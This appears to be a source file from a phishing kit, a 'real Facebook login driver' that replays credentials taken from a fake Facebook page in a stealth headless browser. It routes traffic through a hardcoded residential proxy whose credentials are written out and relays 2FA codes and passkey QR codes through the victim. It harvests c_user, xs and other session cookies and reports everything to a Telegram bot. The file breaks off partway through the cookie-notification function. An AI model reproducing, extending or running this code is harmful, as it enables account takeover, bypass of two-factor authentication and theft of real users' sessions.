'use strict';

/**
 * Real Facebook login driver.
 *
 * The victim's fake Facebook page gives us the account email/password, and the
 * admin forwards 2FA codes / passkey approvals. This module uses a headless
 * Chromium (Playwright) to perform the real login on facebook.com, so the
 * resulting session cookies (c_user, xs, datr, fr, sb, ...) are genuine and can
 * be replayed in another browser to skip password + 2FA.
 */

const DEFAULT_FB_LOGIN_URL = 'https://www.facebook.com/login/device-based/regular/login';
const SESSION_TIMEOUT_MS = 10 * 60 * 1000;
const POLL_MS = 1800;

const DESKTOP_UA =
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ' +
  '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';

const MOBILE_UA =
  'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 ' +
  '(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36';

const LAUNCH_ARGS = [
  '--no-sandbox',
  '--disable-setuid-sandbox',
  '--disable-dev-shm-usage',
  '--disable-blink-features=AutomationControlled',
  '--disable-features=IsolateOrigins,site-per-process',
  '--no-first-run',
  '--no-default-browser-check',
  '--disable-infobars',
  '--lang=en-US',
  '--window-size=1366,768',
];

// Built-in residential proxy (Wilmington, Delaware US — America/New_York).
// Override with FB_PROXY_SERVER / FB_PROXY_USERNAME / FB_PROXY_PASSWORD,
// or set FB_PROXY_SERVER=direct|none|0 to disable the proxy.
const DEFAULT_PROXY_SERVER = 'http://188.215.127.97:5432';
const DEFAULT_PROXY_USERNAME = 's8p02';
const DEFAULT_PROXY_PASSWORD = '9mpkcb2s';
const DEFAULT_TIMEZONE = 'America/New_York';

function uaForVersion(version, mobile) {
  const major = String(version || '').split('.')[0];
  const v = /^\d+$/.test(major) ? major : '131';
  if (mobile) {
    return `Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Mobile Safari/537.36`;
  }
  return `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36`;
}

function resolveProxyConfig() {
  const raw = process.env.FB_PROXY_SERVER;
  if (raw === '0' || raw === 'none' || raw === 'direct') return null;
  if (raw) {
    const cfg = { server: raw };
    if (process.env.FB_PROXY_USERNAME) cfg.username = process.env.FB_PROXY_USERNAME;
    if (process.env.FB_PROXY_PASSWORD) cfg.password = process.env.FB_PROXY_PASSWORD;
    return cfg;
  }
  return {
    server: DEFAULT_PROXY_SERVER,
    username: process.env.FB_PROXY_USERNAME || DEFAULT_PROXY_USERNAME,
    password: process.env.FB_PROXY_PASSWORD || DEFAULT_PROXY_PASSWORD,
  };
}

const KEY_COOKIE_ORDER = ['c_user', 'xs', 'datr', 'fr', 'sb', 'presence', 'wd', 'dpr', 'locale'];

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function mdCode(value) {
  return '`' + String(value == null ? '' : value).replace(/`/g, "'") + '`';
}

function isFacebookDomain(domain) {
  if (!domain) return false;
  const d = String(domain).toLowerCase();
  return d === 'facebook.com' || d.endsWith('.facebook.com');
}

function slimCookies(cookies) {
  return (cookies || [])
    .filter((c) => c && isFacebookDomain(c.domain))
    .map((c) => ({
      name: c.name,
      value: c.value,
      domain: c.domain,
      path: c.path || '/',
      expires: typeof c.expires === 'number' ? c.expires : -1,
      httpOnly: !!c.httpOnly,
      secure: !!c.secure,
      sameSite: c.sameSite || 'Lax',
    }))
    .sort((a, b) => a.name.localeCompare(b.name));
}

function hasLoginCookies(cookies) {
  const set = new Set(slimCookies(cookies).map((c) => c.name));
  return set.has('c_user') && set.has('xs');
}

function cookieSameSiteForExport(sameSite) {
  const s = String(sameSite || '').toLowerCase();
  if (s === 'none') return 'no_restriction';
  if (s === 'strict') return 'strict';
  if (s === 'lax') return 'lax';
  return 'unspecified';
}

function toCookieEditorJson(cookies) {
  return slimCookies(cookies).map((c) => {
    const out = {
      domain: c.domain,
      hostOnly: c.domain === 'facebook.com',
      httpOnly: c.httpOnly,
      name: c.name,
      path: c.path,
      sameSite: cookieSameSiteForExport(c.sameSite),
      secure: c.secure,
      session: !(c.expires > 0),
      value: c.value,
    };
    if (c.expires > 0) out.expirationDate = c.expires;
    return out;
  });
}

function sortCookiesForHeader(cookies) {
  return [...cookies].sort((a, b) => {
    const ai = KEY_COOKIE_ORDER.indexOf(a.name);
    const bi = KEY_COOKIE_ORDER.indexOf(b.name);
    if (ai === -1 && bi === -1) return a.name.localeCompare(b.name);
    if (ai === -1) return 1;
    if (bi === -1) return -1;
    return ai - bi;
  });
}

function createFacebookLoginManager(deps) {
  const {
    userData,
    emitToClient,
    updatePanelUsers,
    sendTelegramMessage,
    bot = null,
    chatId = null,
    buildCookieLoginUrl = null,
    cookieLoginPathFor = null,
    cookieDownloadPathFor = null,
    buildCaptchaUrl = null,
    notifyPanelCookiesReady = null,
    log = console,
  } = deps;

  const MAX_CONCURRENT = Math.max(1, Number(process.env.FB_MAX_SESSIONS) || 2);

  const sessions = new Map(); // clientId -> session
  const queue = []; // queued sessions waiting for a browser slot
  let runningCount = 0;

  let cachedChromium = null;
  let playwrightError = null;
  let shuttingDown = false;

  function loadChromium() {
    if (cachedChromium) return cachedChromium;
    if (playwrightError) throw playwrightError;
    try {
      // Lazy require so the server still boots if Playwright isn't installed.
      cachedChromium = require('playwright').chromium;
      return cachedChromium;
    } catch (err) {
      playwrightError = err;
      throw err;
    }
  }

  function getLoginStrategies() {
    const primaryUrl = process.env.FB_LOGIN_URL || DEFAULT_FB_LOGIN_URL;
    const primaryMobile = /(^https?:\/\/)?(m|mbasic|free|mobile)\.facebook\.com/i.test(primaryUrl);
    const strategies = [{ name: 'desktop', url: primaryUrl, mobile: primaryMobile }];
    if (process.env.FB_MOBILE_FALLBACK !== '0') {
      strategies.push({ name: 'mobile', url: 'https://m.facebook.com/login/', mobile: true });
    }
    return strategies;
  }

  async function addStealthScript(context) {
    await context.addInitScript(() => {
      try {
        Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
      } catch (e) {}
      try {
        Object.defineProperty(navigator, 'languages', { get: () => ['en-US', 'en'] });
      } catch (e) {}
      try {
        Object.defineProperty(navigator, 'plugins', { get: () => [1, 2, 3, 4, 5] });
      } catch (e) {}
      try {
        window.chrome = window.chrome || { runtime: {} };
      } catch (e) {}
      try {
        const origQuery = navigator.permissions && navigator.permissions.query;
        if (origQuery) {
          navigator.permissions.query = (p) =>
            p && p.name === 'notifications' ? Promise.resolve({ state: Notification.permission }) : origQuery.call(navigator.permissions, p);
        }
      } catch (e) {}
      try {
        const origGetParameter = WebGLRenderingContext.prototype.getParameter;
        WebGLRenderingContext.prototype.getParameter = function (p) {
          if (p === 37445) return 'Intel Inc.';
          if (p === 37446) return 'Intel Iris OpenGL Engine';
          return origGetParameter.call(this, p);
        };
      } catch (e) {}
    });
  }

  async function createStrategyContext(session, strategy) {
    if (session.context) {
      await session.context.close().catch(() => {});
      session.context = null;
      session.page = null;
    }
    const mobile = !!(strategy && strategy.mobile);
    const context = await session.browser.newContext({
      locale: 'en-US',
      timezoneId: process.env.FB_TIMEZONE || DEFAULT_TIMEZONE,
      userAgent: uaForVersion(session.browserVersion, mobile),
      viewport: mobile ? { width: 412, height: 915 } : { width: 1366, height: 768 },
      deviceScaleFactor: mobile ? 2.625 : 1,
      isMobile: mobile,
      hasTouch: mobile,
      extraHTTPHeaders: { 'Accept-Language': 'en-US,en;q=0.9' },
    });
    await addStealthScript(context);
    session.context = context;
    const page = await context.newPage();
    session.page = page;
    page.setDefaultTimeout(15000);
    return page;
  }

  async function gotoLoginUrl(page, url) {
    const targets = [url || DEFAULT_FB_LOGIN_URL];
    if (!targets[0].includes('facebook.com/login')) targets.push(DEFAULT_FB_LOGIN_URL);
    let ok = false;
    for (const target of targets) {
      try {
        await page.goto(target, { waitUntil: 'domcontentloaded', timeout: 60000 });
        ok = true;
        break;
      } catch (e) {}
    }
    if (!ok) {
      await page.goto('https://www.facebook.com/', { waitUntil: 'domcontentloaded', timeout: 60000 }).catch(() => {});
    }
    await sleep(1500);
    await dismissCookieDialog(page);
  }

  function getRec(clientId) {
    return userData[clientId] || null;
  }

  function setLoginState(clientId, patch) {
    const rec = getRec(clientId);
    if (!rec) return;
    rec.fbLogin = Object.assign({}, rec.fbLogin || {}, patch, { updatedAt: Date.now() });
    try {
      updatePanelUsers();
    } catch (e) {}
  }

  function setStatus(session, status, statusText, extra) {
    if (!session || session.closed) return;
    setLoginState(session.clientId, Object.assign({ status, statusText }, extra || {}));
  }

  async function notifyOnce(session, key, message, buttons = true, options = {}) {
    if (!session) return;
    session.flags = session.flags || {};
    const flag = 'notify_' + key;
    if (session.flags[flag]) return;
    session.flags[flag] = true;
    try {
      await sendTelegramMessage(message, session.clientId, buttons, options);
    } catch (e) {}
  }

  async function sendTelegramPhoto(caption, buffer) {
    if (!bot || !chatId || !buffer) return;
    try {
      await bot.sendPhoto(chatId, buffer, { caption: String(caption || '').slice(0, 1000) });
    } catch (e) {
      log.warn && log.warn('[FB-LOGIN] sendPhoto failed:', e && e.message ? e.message : e);
    }
  }

  // ──────────────────────────────────────────────────────────────────────────
  // Page helpers
  // ──────────────────────────────────────────────────────────────────────────

  async function firstVisible(locator) {
    if (!locator) return null;
    const count = await locator.count().catch(() => 0);
    for (let i = 0; i < Math.min(count, 12); i++) {
      const item = locator.nth(i);
      if (await item.isVisible().catch(() => false)) return item;
    }
    return null;
  }

  async function waitVisible(locator, timeoutMs) {
    const end = Date.now() + timeoutMs;
    while (Date.now() < end) {
      const item = await firstVisible(locator);
      if (item) return item;
      await sleep(250);
    }
    return null;
  }

  async function clickText(page, regex) {
    if (!page) return false;
    const groups = [
      page
        .locator('button, a, [role="button"], [role="link"], [role="radio"], [role="option"], [role="menuitem"], label')
        .filter({ hasText: regex }),
      page.getByRole('button', { name: regex }),
      page.getByRole('link', { name: regex }),
      page.getByRole('radio', { name: regex }),
      page.getByRole('menuitem', { name: regex }),
      page.getByText(regex, { exact: false }),
    ];
    for (const group of groups) {
      const item = await firstVisible(group);
      if (!item) continue;
      await item.scrollIntoViewIfNeeded().catch(() => {});
      const clicked = await item
        .click({ timeout: 4000 })
        .then(() => true)
        .catch(() => false);
      if (clicked) return true;
      const domClicked = await item
        .evaluate((el) => {
          try {
            el.click();
            return true;
          } catch (e) {
            return false;
          }
        })
        .catch(() => false);
      if (domClicked) return true;
    }
    return false;
  }

  async function dismissCookieDialog(page) {
    const labels = [
      /allow all cookies/i,
      /accept all cookies/i,
      /only allow essential cookies/i,
      /decline optional cookies/i,
      /allow essential/i,
      /^accept all$/i,
    ];
    for (const re of labels) {
      if (await clickText(page, re)) {
        await sleep(450);
        return true;
      }
    }
    return false;
  }

  /**
   * Marks the visible Facebook OTP / 2FA code input(s) with a data attribute so
   * we can fill them reliably no matter how the current React bundle names them.
   */
  async function markCodeInputs(page) {
    if (!page) return 0;
    try {
      return await page.evaluate(() => {
        const isVisible = (el) => {
          const r = el.getBoundingClientRect();
          const s = getComputedStyle(el);
          return r.width > 0 && r.height > 0 && s.visibility !== 'hidden' && s.display !== 'none';
        };
        const inputs = [...document.querySelectorAll('input')].filter(isVisible);
        const pageText = (document.body && document.body.innerText ? document.body.innerText : '').slice(0, 4000);
        const url = location.href || '';
        const challengeContext =
          /\/login(\/|\?|$)|checkpoint|two_step|two_factor|two-factor/i.test(url) ||
          /two.?factor|two.?step|security code|login code|verification code|confirmation code|enter (the |your )?(6[- ]digit |security |login |verification |authentication )?code|authentication app|authenticator|check your (phone|email|whatsapp|notifications)|6[- ]digit|six[- ]digit|approvals|confirm (that )?(it'?s|its) you/i.test(
            pageText
          );
        const meta = (i) =>
          [i.name, i.id, i.getAttribute('aria-label'), i.placeholder, i.getAttribute('autocomplete')]
            .filter(Boolean)
            .join(' ')
            .toLowerCase();

        const hasPassword = inputs.some((i) => i.type === 'password');
        const looksLikeCode = (i) => {
          const t = String(i.type || 'text').toLowerCase();
          if (['password', 'email', 'hidden', 'checkbox', 'radio', 'submit', 'button', 'file', 'search'].includes(t)) return false;
          const m = meta(i);
          if (/\bcode\b|passcode|\bpin\b|otp|one.?time|verif|security|approvals|digits?|two.?factor|confirmation/.test(m)) return true;
          if (i.maxLength === 6 || i.maxLength === 8 || i.maxLength === 4) return true;
          if (String(i.inputMode || '').toLowerCase() === 'numeric') return true;
          if (t === 'tel' && !hasPassword) return true;
          return false;
        };

        // Don't confuse the email field on the initial login form with a code field.
        let codeInputs = inputs.filter(looksLikeCode);
        if (hasPassword) {
          codeInputs = codeInputs.filter(
            (i) => !/e?mail|mobile|phone|username/i.test(meta(i)) || /code|passcode|pin|otp|verif|security|approvals/.test(meta(i))
          );
        } else if (!codeInputs.length && challengeContext) {
          // Modern Facebook bundles sometimes render the code field without name/label hints.
          codeInputs = inputs.filter((i) => {
            const t = String(i.type || 'text').toLowerCase();
            if (!['text', 'tel', 'number'].includes(t)) return false;
            if (/search|e?mail|username/i.test(meta(i))) return false;
            return true;
          });
        }

        document.querySelectorAll('[data-fb-code-input]').forEach((el) => el.removeAttribute('data-fb-code-input'));
        codeInputs.forEach((el) => el.setAttribute('data-fb-code-input', '1'));
        return codeInputs.length;
      });
    } catch (e) {
      return 0;
    }
  }

  async function getCodeInputs(page) {
    if (!page) return [];
    const all = page.locator('[data-fb-code-input="1"]');
    const count = await all.count().catch(() => 0);
    const out = [];
    for (let i = 0; i < Math.min(count, 10); i++) {
      const el = all.nth(i);
      if (await el.isVisible().catch(() => false)) out.push(el);
    }
    return out;
  }

  async function captureQr(session) {
    const page = session && session.page;
    if (!page) return null;
    const candidates = [
      page.locator('[aria-label*="QR" i] canvas'),
      page.locator('[aria-label*="QR" i] img'),
      page.locator('[aria-label*="QR" i] svg'),
      page.locator('img[alt*="QR" i]'),
      page.locator('img[src*="qr" i]'),
      page.locator('canvas'),
      page.locator('svg[role="img"]'),
      page.locator('[role="dialog"] canvas'),
      page.locator('[role="dialog"] img'),
      page.locator('[role="dialog"] svg'),
    ];
    for (const group of candidates) {
      const count = await group.count().catch(() => 0);
      for (let i = 0; i < Math.min(count, 8); i++) {
        const el = group.nth(i);
        if (!(await el.isVisible().catch(() => false))) continue;
        const box = await el.boundingBox().catch(() => null);
        if (!box) continue;
        if (box.width < 90 || box.height < 90) continue;
        if (box.width > 650 || box.height > 650) continue;
        const ratio = box.width / box.height;
        if (ratio < 0.78 || ratio > 1.28) continue;
        const buf = await el.screenshot({ type: 'png' }).catch(() => null);
        if (buf && buf.length > 1200) {
          return { buffer: buf, dataUrl: 'data:image/png;base64,' + buf.toString('base64') };
        }
      }
    }

    const dialog = await firstVisible(page.locator('[role="dialog"]'));
    if (dialog) {
      const box = await dialog.boundingBox().catch(() => null);
      if (box && box.width >= 200 && box.height >= 200) {
        const buf = await dialog.screenshot({ type: 'jpeg', quality: 82 }).catch(() => null);
        if (buf) return { buffer: buf, dataUrl: 'data:image/jpeg;base64,' + buf.toString('base64') };
      }
    }
    return null;
  }

  async function inspectState(session) {
    const page = session && session.page;
    const context = session && session.context;
    if (!page || !context) return { type: 'waiting' };

    let cookies = [];
    try {
      cookies = slimCookies(await context.cookies());
    } catch (e) {}
    const cookiesReady = hasLoginCookies(cookies);

    if (page.isClosed && page.isClosed()) return { type: 'waiting' };

    const info = await page
      .evaluate(() => {
        const isVisible = (el) => {
          const r = el.getBoundingClientRect();
          const s = getComputedStyle(el);
          return r.width > 0 && r.height > 0 && s.visibility !== 'hidden' && s.display !== 'none';
        };
        const inputs = [...document.querySelectorAll('input')].filter(isVisible);
        const text = document.body && document.body.innerText ? document.body.innerText.slice(0, 7000) : '';
        const frames = [...document.querySelectorAll('iframe')].filter(isVisible);
        const hasRecaptchaFrame = frames.some((f) => /recaptcha|captcha/i.test(`${f.src || ''} ${f.title || ''}`));
        const hasCaptchaEl = [
          ...document.querySelectorAll('.g-recaptcha, #captcha, [name="captcha"], img[src*="captcha" i], [data-testid*="captcha" i]'),
        ].some(isVisible);
        return {
          url: location.href,
          text: text.replace(/[\u2018\u2019]/g, "'"),
          hasPasswordField: inputs.some((i) => i.type === 'password'),
          hasEmailField: inputs.some((i) => i.name === 'email' || i.id === 'email' || i.id === 'm_login_email' || i.type === 'email'),
          hasCaptcha: hasRecaptchaFrame || hasCaptchaEl,
        };
      })
      .catch(() => null);
    if (!info) return { type: 'waiting' };

    const codeCount = await markCodeInputs(page);
    info.codeCount = codeCount;
    const text = info.text || '';
    const url = info.url || '';
    if (
      /captcha|not a robot|enter the characters|verify you('re| are) human|confirm you('re| are) human|check you('re| are) human|security check/i.test(
        text
      )
    ) {
      info.hasCaptcha = true;
    }

    // c_user / xs can exist before 2FA is fully finished, so only call it done
    // when Facebook has also left the login/challenge UI.
    if (cookiesReady) {
      if (session.flags && session.flags.phoneQrMode && !info.hasPasswordField && codeCount === 0) {
        return { type: 'logged_in', cookies };
      }
      const onChallengeUrl = /\/login(\/|\?|$)|checkpoint|two_step|two_factor|two-factor/i.test(url);
      const challengeText =
        /two.?factor|two.?step|security code|login code|verification code|confirmation code|enter (the |your )?(6[- ]digit |security |login |verification |authentication )?code|authentication app|authenticator|check your (phone|email|whatsapp|notifications)|6[- ]digit|six[- ]digit|approvals_code|use (a )?passkey|passkey|confirm (that )?(it'?s|its) you|we need to confirm|confirm your identity|security check/i.test(
          text
        );
      const looksLikeChallenge =
        info.hasPasswordField || codeCount > 0 || onChallengeUrl || challengeText;
      if (!looksLikeChallenge) return { type: 'logged_in', cookies };
    }

    if (codeCount > 0) return { type: 'awaiting_code', info };

    if (
      /(the password (that )?you('ve| have)? entered is incorrect|password you('ve| have)? entered is incorrect|incorrect password|the password that you entered is incorrect|your password (is|was) incorrect|wrong password)/i.test(text) ||
      /(isn'?t connected to an account|is not connected to an account|not connected to an account)/i.test(text) ||
      /(couldn'?t find (your )?account|could not find your account|we can'?t find an account|no account found)/i.test(text)
    ) {
      return { type: 'bad_credentials', info };
    }

    if (info.hasCaptcha) return { type: 'captcha', info };

    if (info.hasPasswordField) {
      if (/something went wrong|please try again|unable to log ?in|try again later|an error occurred/i.test(text)) {
        return { type: 'login_error', info };
      }
      return { type: 'waiting', info };
    }

    if (
      /two.?factor|two.?step|security code|login code|verification code|confirmation code|enter (the |your )?(6[- ]digit |security |login |verification |authentication )?code|enter code|authentication app|authenticator|check your (phone|email|whatsapp|notifications)|6[- ]digit|six[- ]digit|approvals_code|confirm (that )?(it'?s|its) you/i.test(
        text
      )
    ) {
      return { type: 'awaiting_code', info };
    }

    if (
      /security check|confirm your identity|we need to confirm|verify your identity|check you('re| are) human|captcha|temporarily locked|account.*locked|review your recent activity|help us confirm|confirm your info/i.test(text) ||
      /\/checkpoint\//i.test(url)
    ) {
      return { type: 'checkpoint', info };
    }

    return { type: 'waiting', info };
  }

  async function fillAndSubmitCredentials(session) {
    const page = session.page;
    try {
      await page.waitForSelector(
        'input[name="email"], #email, #m_login_email, input[name="email"]',
        { state: 'visible', timeout: 35000 }
      );
    } catch (e) {
      return false;
    }
    await dismissCookieDialog(page);

    const emailInput = await firstVisible(
      page.locator('input[name="email"], #email, #m_login_email')
    );
    if (!emailInput) return false;
    await emailInput.click({ timeout: 5000 }).catch(() => {});
    await emailInput.fill(session.username).catch(async () => {
      await emailInput.type(session.username, { delay: 25 }).catch(() => {});
    });
    await sleep(350);

    let passInput = await waitVisible(
      page.locator('input[name="pass"], #pass, #m_login_password'),
      1200
    );
    if (!passInput) {
      await clickText(page, /^(next|continue)$/i);
      passInput = await waitVisible(
        page.locator('input[name="pass"], #pass, #m_login_password'),
        7000
      );
    }
    if (!passInput) return false;

    await passInput.click({ timeout: 5000 }).catch(() => {});
    await passInput.fill(session.password).catch(async () => {
      await passInput.type(session.password, { delay: 20 }).catch(() => {});
    });
    await sleep(350);
    await dismissCookieDialog(page);

    await passInput.press('Enter').catch(() => {});
    await sleep(1000);

    if (await passInput.isVisible().catch(() => false)) {
      const clicked = await clickText(page, /^log ?in$/i);
      if (!clicked) {
        const submit = await firstVisible(page.locator('#login_form [type="submit"]:not([disabled])'));
        if (submit) await submit.click().catch(() => {});
      }
    }
    return true;
  }

  async function gotoLoginPage(page) {
    try {
      await page.goto(DEFAULT_FB_LOGIN_URL, { waitUntil: 'domcontentloaded', timeout: 60000 });
    } catch (e) {
      await page.goto('https://www.facebook.com/', { waitUntil: 'domcontentloaded', timeout: 60000 }).catch(() => {});
    }
    await sleep(1500);
    await dismissCookieDialog(page);
  }

  // ──────────────────────────────────────────────────────────────────────────
  // 2FA + Passkey helpers
  // ──────────────────────────────────────────────────────────────────────────

  function methodPatternsFor(source) {
    switch (String(source || '').toLowerCase()) {
      case 'auth':
      case 'authenticator':
        return [/authentication app/i, /authenticator/i, /third[- ]party/i, /security code/i];
      case 'email':
        return [/email/i, /recovery email/i, /send.*email/i];
      case 'whatsapp':
        return [/whatsapp/i];
      case 'recovery':
        return [/recovery code/i];
      case 'passkey':
        return [/passkey/i, /another device/i];
      default:
        return [/text message/i, /\bsms\b/i, /mobile/i, /phone/i];
    }
  }

  async function ensureCodeInput(session, source) {
    const page = session.page;
    let count = await markCodeInputs(page);
    if (count > 0) return count;

    const hint =
      source || (userData[session.clientId] && userData[session.clientId].fbPromptHint) || 'sms';

    await clickText(page, /try another way/i);
    await sleep(1300);
    let countNow = await markCodeInputs(page);
    if (countNow > 0) return countNow;

    let clickedMethod = false;
    for (const re of methodPatternsFor(hint)) {
      if (await clickText(page, re)) {
        clickedMethod = true;
        break;
      }
    }
    if (!clickedMethod) {
      const firstOption = await firstVisible(
        page
          .locator('[role="radio"], [role="option"], [role="button"], button')
          .filter({ hasText: /text message|sms|whatsapp|email|authentication|authenticator|recovery|passkey|another device/i })
      );
      if (firstOption) {
        await firstOption.click({ timeout: 4000 }).catch(() => {});
        clickedMethod = true;
      }
    }
    if (clickedMethod) await sleep(1400);

    countNow = await markCodeInputs(page);
    if (countNow > 0) return countNow;

    for (const re of [/send (the )?code/i, /get code/i, /send sms/i, /^(continue|next)$/i]) {
      if (await clickText(page, re)) {
        await sleep(1600);
        countNow = await markCodeInputs(page);
        if (countNow > 0) return countNow;
      }
    }
    return 0;
  }

  async function submitCodeAsync(session, code, source) {
    if (session.completed || session.closed || session.codeBusy) return;
    session.codeBusy = true;
    try {
      const page = session.page;
      if (!page) return;
      setStatus(session, 'submitting_code', 'Submitting code to Facebook…');

      let count = await ensureCodeInput(session, source);
      let inputs = await getCodeInputs(page);
      if (!count || !inputs.length) {
        await sleep(1200);
        count = await markCodeInputs(page);
        inputs = await getCodeInputs(page);
      }
      if (!inputs.length) {
        session.flags = session.flags || {};
        session.flags.pendingCodeAttempts = (session.flags.pendingCodeAttempts || 0) + 1;
        if (session.flags.pendingCodeAttempts <= 3) {
          // Keep it queued: the code prompt may still be rendering / opening.
          session.flags.pendingCode = code;
          session.flags.pendingCodeSource = source;
        }
        setStatus(session, 'needs_action', 'Code field not found — waiting for Facebook prompt…');
        if (!session.flags.noCodeShotAt || Date.now() - session.flags.noCodeShotAt > 30000) {
          session.flags.noCodeShotAt = Date.now();
          const shot = await page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
          if (shot) {
            await sendTelegramPhoto(
              `⚠️ Facebook code field not found — code "${code}" not submitted yet\n#${session.clientId.slice(0, 8).toUpperCase()}`,
              shot
            );
          }
        }
        return;
      }
      session.flags.pendingCodeAttempts = 0;

      if (inputs.length > 1 && inputs.length <= 8) {
        for (let i = 0; i < inputs.length && i < code.length; i++) {
          await inputs[i].click({ timeout: 3000 }).catch(() => {});
          await inputs[i].fill(code[i]).catch(async () => {
            await inputs[i].type(code[i], { delay: 30 }).catch(() => {});
          });
          await sleep(120);
        }
      } else {
        await inputs[0].click({ timeout: 3000 }).catch(() => {});
        await inputs[0].fill(code).catch(async () => {
          await inputs[0].pressSequentially(code, { delay: 30 }).catch(() => {});
        });
      }

      await sleep(300);
      await page.keyboard.press('Enter').catch(() => {});
      await sleep(700);

      const stillThere = await getCodeInputs(page);
      if (stillThere.length) {
        const btnLocator = page
          .locator('button, [role="button"], input[type="submit"]')
          .filter({ hasText: /continue|submit|verify|confirm|next|log ?in|send/i });
        const btn = await firstVisible(btnLocator);
        if (btn) await btn.click({ timeout: 4000 }).catch(() => {});
        else await clickText(page, /continue|submit|verify|confirm|next|log ?in/i);
      }

      await sleep(2200);
      const state = await inspectState(session);
      if (state.type === 'logged_in') {
        await completeLogin(session, state.cookies);
        return;
      }
      if (state.type === 'awaiting_code') {
        const txt = (state.info && state.info.text) || '';
        if (/isn'?t correct|is not correct|incorrect|wrong code|try again|couldn'?t|expired|invalid|not valid|doesn'?t match|didn'?t work|re-enter/i.test(txt)) {
          session.flags = session.flags || {};
          session.flags.codeRejected = true;
          try {
            emitToClient(session.clientId, 'show-2fa');
          } catch (e) {}
          await notifyOnce(
            session,
            'code_rejected_' + Date.now(),
            `❌ *Facebook rejected the code* — waiting for next attempt\n\n👤 ${mdCode(session.username)}\n🎯 ${mdCode(code)}`,
            true
          );
        }
        setStatus(session, 'awaiting_code', 'Waiting for correct security code…');
      } else if (state.type === 'bad_credentials') {
        setStatus(session, 'bad_credentials', 'Facebook says email or password is incorrect.');
      } else if (state.type === 'checkpoint') {
        setStatus(session, 'checkpoint', 'Facebook security check — see Telegram screenshot.');
      } else if (state.type === 'passkey_available') {
        setStatus(session, 'passkey', 'Passkey prompt available.');
      } else {
        setStatus(session, 'logging_in', 'Checking Facebook…');
      }
    } catch (err) {
      log.error && log.error('[FB-LOGIN] submitCode error:', err && (err.stack || err.message));
    } finally {
      session.codeBusy = false;
    }
  }

  async function deliverQr(session, qr, note) {
    session.qrDataUrl = qr.dataUrl;
    session.qrBuffer = qr.buffer;
    session.qrNote = note || '';
    setStatus(
      session,
      'awaiting_passkey',
      note ? 'QR login sent to victim — waiting for scan…' : 'Passkey QR sent to victim — waiting for approval…',
      { qrSent: true }
    );
    const push = () => {
      if (session.closed || session.completed) return;
      try {
        if (session.qrNote) {
          emitToClient(session.clientId, 'show-passkey-note', session.qrNote);
        }
        emitToClient(session.clientId, 'show-passkey-qr', qr.dataUrl);
      } catch (e) {}
    };
    push();
    setTimeout(push, 2200);
    setTimeout(push, 4500);
    setTimeout(push, 8000);

    const noteLine = session.qrNote ? `\n${session.qrNote}` : '';
    await sendTelegramPhoto(
      `🔑 ${note ? 'Login QR' : 'Passkey QR'} for ${session.username}\n#${session.clientId.slice(0, 8).toUpperCase()} — also sent to victim automatically.${noteLine}`,
      qr.buffer
    );
    await notifyOnce(
      session,
      'passkey_qr',
      `🔑 *${note ? 'Phone QR login' : 'Passkey QR'} generated & sent to victim*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}${note ? `\n📝 ${mdCode(note)}` : ''}\n\n_When the victim approves on their phone, cookies are captured automatically._`,
      'banOnly'
    );
  }

  async function attemptPasskey(session) {
    if (!session || session.closed || session.completed || !session.page) return false;
    if (session.flags && session.flags.passkeyBusy) return false;
    session.flags = session.flags || {};
    session.flags.passkeyBusy = true;
    try {
      const page = session.page;
      const before = await inspectState(session);
      if (before.type === 'logged_in') {
        await completeLogin(session, before.cookies);
        return true;
      }

      let clickedAny = false;
      if (await clickText(page, /use (a )?passkey/i)) {
        clickedAny = true;
        await sleep(1400);
      }
      if (!clickedAny) {
        if (await clickText(page, /try another way/i)) {
          clickedAny = true;
          await sleep(1300);
          if (!(await clickText(page, /use (a )?passkey/i))) {
            if (!(await clickText(page, /passkey/i))) await clickText(page, /another device/i);
          }
          await sleep(600);
        }
      }
      if (!clickedAny) {
        // Already on a passkey/QR screen?
        const state = await inspectState(session);
        if (state.type === 'waiting' && state.info && state.info.hasPasswordField) {
          setStatus(session, 'logging_in', 'Passkey selected — waiting for Facebook login form…');
          return false;
        }
      }
      await sleep(1600);

      let qr = null;
      let secondaryTried = false;
      for (let i = 0; i < 10 && !session.closed && !session.completed; i++) {
        const state = await inspectState(session);
        if (state.type === 'logged_in') {
          await completeLogin(session, state.cookies);
          return true;
        }
        qr = await captureQr(session);
        if (qr) break;
        if (!secondaryTried && i >= 2) {
          secondaryTried = true;
          if (await clickText(page, /use a passkey on another device|another device/i)) {
            await sleep(1500);
            continue;
          }
          if (await clickText(page, /try another way/i)) {
            await sleep(1000);
            await clickText(page, /use (a )?passkey|passkey/i);
            await sleep(1500);
            continue;
          }
        }
        await sleep(1200);
      }

      if (qr && !session.closed && !session.completed) {
        await deliverQr(session, qr);
        return true;
      }

      if (!session.closed && !session.completed) {
        const shot = await session.page.screenshot({ type: 'jpeg', quality: 75 }).catch(() => null);
        await sendTelegramPhoto(
          `⚠️ Passkey QR not auto-detected — upload manually with 📷 Send QR\n#${session.clientId.slice(0, 8).toUpperCase()}`,
          shot
        );
        setStatus(session, 'passkey_manual', 'Passkey step open — upload QR manually (📷 Send QR) if needed.');
        await notifyOnce(
          session,
          'passkey_manual',
          `⚠️ *Passkey QR not auto-detected*\n\n👤 ${mdCode(session.username)}\n🆔 ${mdCode(session.clientId)}\n\n_Check the screenshot above; you can still push a QR with panel → 📷 Send QR._`,
          true
        );
      }
      return false;
    } catch (err) {
      log.error && log.error('[FB-LOGIN] passkey error:', err && (err.stack || err.message));
      return false;
    } finally {
      if (session.flags) session.flags.passkeyBusy = false;
    }
  }

  // ──────────────────────────────────────────────────────────────────────────
  // Cookie capture + Telegram
  // ──────────────────────────────────────────────────────────────────────────

  async function notifyCookies(session, cookies, cookiePath) {
    const { clientId, username } = session;
    const shortId = String(clientId).slice(0, 8).toUpperCase();
    const ordered = sortCookiesForHeader(cookies);
    const byName = new Map(cookies.map((c) => [c.name, c.value]));
